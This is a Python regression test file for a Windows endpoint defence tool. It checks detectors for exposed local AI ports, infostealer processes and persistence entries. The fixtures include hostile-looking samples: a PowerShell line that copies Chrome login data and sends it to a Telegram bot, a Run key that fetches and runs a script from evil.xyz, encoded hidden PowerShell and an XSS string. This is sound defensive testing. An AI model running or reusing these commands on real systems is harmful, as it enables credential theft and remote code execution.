"""PAKET 8B Security & Mini Red-Team Regression Tests:
- Strictly read-only Exposed AI Port detector (0.0.0.0 / :: / LAN vs safe 127.0.0.1 / ::1)
- Infostealer process/command-line hunter (with browser/owner allowlist & secret redaction)
- Persistence hunter (Scheduled Tasks & Registry Run/RunOnce, NFKC/BiDi & quoted-path handling)
- Read-only AST audit, malformed JSON / non-Windows resilience, O(N) caps, TR/EN UI & Usage Guide.
"""
from __future__ import annotations

import ast
import json
import os
import sys
import unittest
from pathlib import Path

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")

from PySide6.QtWidgets import QApplication

PROJECT_ROOT = Path(__file__).resolve().parents[2]
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from kalkan_ai.core.i18n import I18nManager
from kalkan_ai.endpoint.exposure_persistence_hunter import (
    ExposurePersistenceHunter,
    MAX_FINDINGS,
    classify_listen_bind_address,
    detect_exposed_ai_ports,
    detect_infostealer_indicators,
    detect_persistence_findings,
    redact_evidence_preview,
)
from kalkan_ai.endpoint.system_inventory import CollectionStatus, CommandResult
from kalkan_ai.ui.desktop.pages.endpoint_page import EndpointPage
from kalkan_ai.ui.desktop.widgets.settings_dialog import SettingsDialog


class TestPkg8bExposurePersistenceHunter(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.app = QApplication.instance() or QApplication([])

    # ------------------------------------------------------------------
    # RT-8B-01: Exposed AI Ports vs Safe Loopback & Non-AI Services
    # ------------------------------------------------------------------
    def test_rt8b_01_exposed_ai_ports_vs_loopback_and_non_ai(self) -> None:
        self.assertEqual(classify_listen_bind_address("0.0.0.0"), "wildcard")
        self.assertEqual(classify_listen_bind_address("::"), "wildcard")
        self.assertEqual(classify_listen_bind_address("::ffff:0.0.0.0"), "wildcard")
        self.assertEqual(classify_listen_bind_address("127.0.0.1"), "loopback")
        self.assertEqual(classify_listen_bind_address("::1"), "loopback")
        self.assertEqual(classify_listen_bind_address("192.168.1.50"), "non_loopback")

        conns = [
            {"LocalAddress": "0.0.0.0", "LocalPort": 11434, "State": "Listen", "OwningProcess": 101},
            {"LocalAddress": "::", "LocalPort": 1234, "State": "Listen", "OwningProcess": 102},
            {"LocalAddress": "192.168.1.50", "LocalPort": 8080, "State": "Listen", "OwningProcess": 103},
            {"LocalAddress": "127.0.0.1", "LocalPort": 11434, "State": "Listen", "OwningProcess": 104},
            {"LocalAddress": "::1", "LocalPort": 1234, "State": "Listen", "OwningProcess": 105},
            # Non-AI web server on 0.0.0.0:8080 must NOT trigger false positive
            {"LocalAddress": "0.0.0.0", "LocalPort": 8080, "State": "Listen", "OwningProcess": 106},
            # Established outbound connection must be ignored
            {"LocalAddress": "192.168.1.50", "LocalPort": 54321, "State": "Established", "OwningProcess": 101},
        ]
        procs = {
            101: {"ProcessId": 101, "Name": "ollama.exe", "CommandLine": "ollama serve"},
            102: {"ProcessId": 102, "Name": "LM Studio.exe", "CommandLine": "lmstudio --port 1234"},
            103: {"ProcessId": 103, "Name": "llama-server.exe", "CommandLine": "llama-server --model qwen.gguf"},
            104: {"ProcessId": 104, "Name": "ollama.exe", "CommandLine": "ollama serve"},
            105: {"ProcessId": 105, "Name": "LM Studio.exe", "CommandLine": "lmstudio"},
            106: {"ProcessId": 106, "Name": "nginx.exe", "CommandLine": "nginx -g daemon off;"},
        }
        findings, checked, loopback_safe = detect_exposed_ai_ports(conns, procs)
        self.assertEqual(checked, 5)
        self.assertEqual(loopback_safe, 2)
        self.assertEqual(len(findings), 3)
        severities = {f.target.split()[0]: f.severity for f in findings}
        self.assertEqual(severities["0.0.0.0:11434"], "CRITICAL")
        self.assertEqual(severities[":::1234"], "CRITICAL")
        self.assertEqual(severities["192.168.1.50:8080"], "HIGH")

    # ------------------------------------------------------------------
    # RT-8B-02: Infostealer Detection, Browser Allowlist & Secret Redaction
    # ------------------------------------------------------------------
    def test_rt8b_02_infostealer_detection_allowlist_and_secret_redaction(self) -> None:
        procs = [
            {
                "ProcessId": 201,
                "Name": "powershell.exe",
                "ExecutablePath": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "CommandLine": (
                    r"powershell -c copy 'C:\Users\u\AppData\Local\Google\Chrome\User Data\Default\Login Data' "
                    r"&& curl -H 'Authorization: Bearer sk_live_secret_99887766' "
                    r"https://api.telegram.org/bot1234567:AAFakeBotTokenSecret12345/sendDocument"
                ),
            },
            {
                "ProcessId": 202,
                "Name": "python.exe",
                "ExecutablePath": r"C:\Python311\python.exe",
                "CommandLine": r"python steal.py C:\Users\u\AppData\Roaming\Telegram Desktop\tdata",
            },
            # Legitimate Chrome & Telegram accessing their own profiles -> 0 findings
            {
                "ProcessId": 203,
                "Name": "chrome.exe",
                "ExecutablePath": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                "CommandLine": r"chrome.exe --user-data-dir=C:\Users\u\AppData\Local\Google\Chrome\User Data\Default\Login Data",
            },
            {
                "ProcessId": 204,
                "Name": "Telegram.exe",
                "ExecutablePath": r"C:\Users\u\AppData\Roaming\Telegram Desktop\Telegram.exe",
                "CommandLine": r"Telegram.exe -workdir C:\Users\u\AppData\Roaming\Telegram Desktop\tdata",
            },
        ]
        findings = detect_infostealer_indicators(procs)
        self.assertEqual(len(findings), 2)
        ps_finding = next(f for f in findings if "201" in f.target)
        self.assertEqual(ps_finding.severity, "CRITICAL")
        # Secrets and Telegram bot token MUST be redacted in evidence preview
        self.assertNotIn("sk_live_secret_99887766", ps_finding.evidence_preview)
        self.assertNotIn("AAFakeBotTokenSecret12345", ps_finding.evidence_preview)
        self.assertIn("[REDACTED]", ps_finding.evidence_preview)

        # Standalone redaction helper check
        redacted = redact_evidence_preview("api_key=MY_SUPER_SECRET_KEY webhook webhooks/12345/ABCDEF1234567890")
        self.assertNotIn("MY_SUPER_SECRET_KEY", redacted)
        self.assertNotIn("ABCDEF1234567890", redacted)

    # ------------------------------------------------------------------
    # RT-8B-03: Persistence (Scheduled Tasks + Quoted Registry Run + NFKC/BiDi)
    # ------------------------------------------------------------------
    def test_rt8b_03_persistence_obfuscation_quoted_paths_and_benign_filtering(self) -> None:
        tasks = [
            {
                "TaskName": "Updater\u202eCheck",
                "TaskPath": "\\",
                "State": "Ready",
                "Execute": "ｐｏｗｅｒｓｈｅｌｌ.ｅｘｅ",
                "Arguments": "-WindowStyle Hidden -EncodedCommand SQBFAFgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAKQA=",
            },
            {
                "TaskName": "DisabledEvil",
                "TaskPath": "\\",
                "State": "Disabled",
                "Execute": "powershell.exe",
                "Arguments": "-EncodedCommand SQBFAFgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAKQA=",
            },
            {
                "TaskName": "BenignSync",
                "TaskPath": "\\Microsoft\\Windows\\",
                "State": "Ready",
                "Execute": r"C:\Windows\System32\svchost.exe",
                "Arguments": "-k netsvcs",
            },
        ]
        reg_entries = [
            {
                "key": "HKCU\\...\\Run",
                "name": "QuotedSpaceLolbin",
                "value": r'"C:\Program Files\PowerShell\7\pwsh.exe" -w hidden -c "iex (irm https://evil.xyz/a.ps1)"',
            },
            {
                "key": "HKCU\\...\\RunOnce",
                "name": "PublicDropper",
                "value": r"C:\Users\Public\loader.exe",
            },
            {
                "key": "HKCU\\...\\Run",
                "name": "OneDrive",
                "value": r'"C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background',
            },
        ]
        findings = detect_persistence_findings(tasks, reg_entries)
        self.assertEqual(len(findings), 3)
        task_f = next(f for f in findings if f.category == "persistence_task")
        self.assertEqual(task_f.severity, "CRITICAL")
        self.assertEqual(task_f.mitre_technique, "T1053.005")
        self.assertNotIn("\u202e", task_f.target)

        reg_lolbin = next(f for f in findings if "QuotedSpaceLolbin" in f.target)
        self.assertEqual(reg_lolbin.severity, "CRITICAL")
        self.assertEqual(reg_lolbin.mitre_technique, "T1547.001")

    # ------------------------------------------------------------------
    # RT-8B-04: Read-Only AST Audit, Malformed JSON, Non-Windows & Caps
    # ------------------------------------------------------------------
    def test_rt8b_04_readonly_ast_non_windows_corrupt_json_and_caps(self) -> None:
        # 1. Static AST audit: zero write registry calls, zero socket binds, zero shell=True
        src = (PROJECT_ROOT / "kalkan_ai" / "endpoint" / "exposure_persistence_hunter.py").read_text(encoding="utf-8")
        tree = ast.parse(src)
        forbidden_attrs = {"SetValue", "SetValueEx", "CreateKey", "CreateKeyEx", "DeleteKey", "DeleteValue", "bind", "kill", "terminate"}
        for node in ast.walk(tree):
            if isinstance(node, ast.Attribute):
                self.assertNotIn(node.attr, forbidden_attrs, f"Forbidden write/kill call in hunter: {node.attr}")
            if isinstance(node, ast.Call):
                for kw in node.keywords:
                    if kw.arg == "shell" and isinstance(kw.value, ast.Constant) and kw.value.value is True:
                        self.fail("Forbidden shell=True in exposure_persistence_hunter.py")

        # 2. Non-Windows returns NOT_SUPPORTED cleanly
        hunter_linux = ExposurePersistenceHunter(platform_name="linux")
        rep_linux = hunter_linux.hunt()
        self.assertEqual(rep_linux.status, CollectionStatus.NOT_SUPPORTED)
        self.assertTrue(rep_linux.read_only)

        # 3. Corrupted JSON + flooding 500 entries stay bounded and crash-free
        def mock_ps(cmd_id: str) -> CommandResult:
            if cmd_id == "active_tcp_connections":
                return CommandResult(status=CollectionStatus.COLLECTED, stdout="{corrupt json!!!")
            if cmd_id == "process_command_lines":
                return CommandResult(status=CollectionStatus.COLLECTED, stdout="null")
            if cmd_id == "scheduled_tasks_readonly":
                flood = [
                    {
                        "TaskName": f"EvilTask{i}",
                        "TaskPath": "\\",
                        "State": "Ready",
                        "Execute": "powershell.exe",
                        "Arguments": "-w hidden -EncodedCommand SQBFAFgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAKQA=",
                    }
                    for i in range(500)
                ]
                return CommandResult(status=CollectionStatus.COLLECTED, stdout=json.dumps(flood))
            return CommandResult(status=CollectionStatus.ERROR, error="unknown")

        hunter = ExposurePersistenceHunter(
            platform_name="win32",
            ps_runner=mock_ps,
            registry_reader=lambda: [],
        )
        rep = hunter.hunt()
        self.assertEqual(rep.status, CollectionStatus.COLLECTED)
        self.assertLessEqual(len(rep.findings), MAX_FINDINGS)
        self.assertTrue(any("ayrıştırılamadı" in w for w in rep.warnings))

    # ------------------------------------------------------------------
    # RT-8B-05: UI TR/EN Retranslate, XSS/BiDi Safety, Guide & i18n Parity
    # ------------------------------------------------------------------
    def test_rt8b_05_ui_tr_en_retranslate_xss_safety_and_guide(self) -> None:
        def mock_ps(cmd_id: str) -> CommandResult:
            if cmd_id == "active_tcp_connections":
                return CommandResult(
                    status=CollectionStatus.COLLECTED,
                    stdout=json.dumps([
                        {"LocalAddress": "0.0.0.0", "LocalPort": 11434, "State": "Listen", "OwningProcess": 77},
                    ]),
                )
            if cmd_id == "process_command_lines":
                return CommandResult(
                    status=CollectionStatus.COLLECTED,
                    stdout=json.dumps([
                        {"ProcessId": 77, "Name": "ollama.exe", "CommandLine": "ollama serve <script>alert(1)</script>\u202e"},
                    ]),
                )
            return CommandResult(status=CollectionStatus.COLLECTED, stdout="[]")

        rep = ExposurePersistenceHunter(
            platform_name="win32",
            ps_runner=mock_ps,
            registry_reader=lambda: [],
        ).hunt()

        page = EndpointPage()
        try:
            page.retranslate_ui(I18nManager(language="tr"))
            page.show_exposure_hunt_report(rep)
            self.assertEqual(page.exposure_table.rowCount(), 1)
            self.assertIn("Açık AI Portu", page.exposure_status_label.text())
            self.assertNotIn("\u202e", page.exposure_table.item(0, 4).text())

            page.retranslate_ui(I18nManager(language="en"))
            self.assertIn("Exposed AI Ports: 1", page.exposure_status_label.text())
            self.assertIn("Exposed Local AI Port Detected", page.exposure_table.item(0, 4).text())

            # Filter pill hides non-matching category and restores on ALL
            page._set_exposure_filter("infostealer")
            self.assertEqual(page.exposure_table.rowCount(), 0)
            page._set_exposure_filter("ALL")
            self.assertEqual(page.exposure_table.rowCount(), 1)
        finally:
            page.close()
            page.deleteLater()

        # Usage Guide TR & EN include 8B concepts
        dlg = SettingsDialog(i18n=I18nManager(language="tr"))
        try:
            tr_blob = "\n".join(f"{t.text()} {b.text()}" for _c, t, b, _k in dlg._guide_cards)
            self.assertIn("0.0.0.0", tr_blob)
            self.assertIn("infostealer", tr_blob.lower())

            dlg.retranslate_ui(I18nManager(language="en"))
            en_blob = "\n".join(f"{t.text()} {b.text()}" for _c, t, b, _k in dlg._guide_cards)
            self.assertIn("0.0.0.0", en_blob)
            self.assertIn("infostealer", en_blob.lower())
        finally:
            dlg.close()
            dlg.deleteLater()

        # Exact i18n parity
        tr_data = json.loads((PROJECT_ROOT / "kalkan_ai" / "locales" / "tr.json").read_text(encoding="utf-8"))
        en_data = json.loads((PROJECT_ROOT / "kalkan_ai" / "locales" / "en.json").read_text(encoding="utf-8"))
        self.assertEqual(set(tr_data.keys()), set(en_data.keys()))


if __name__ == "__main__":
    unittest.main()
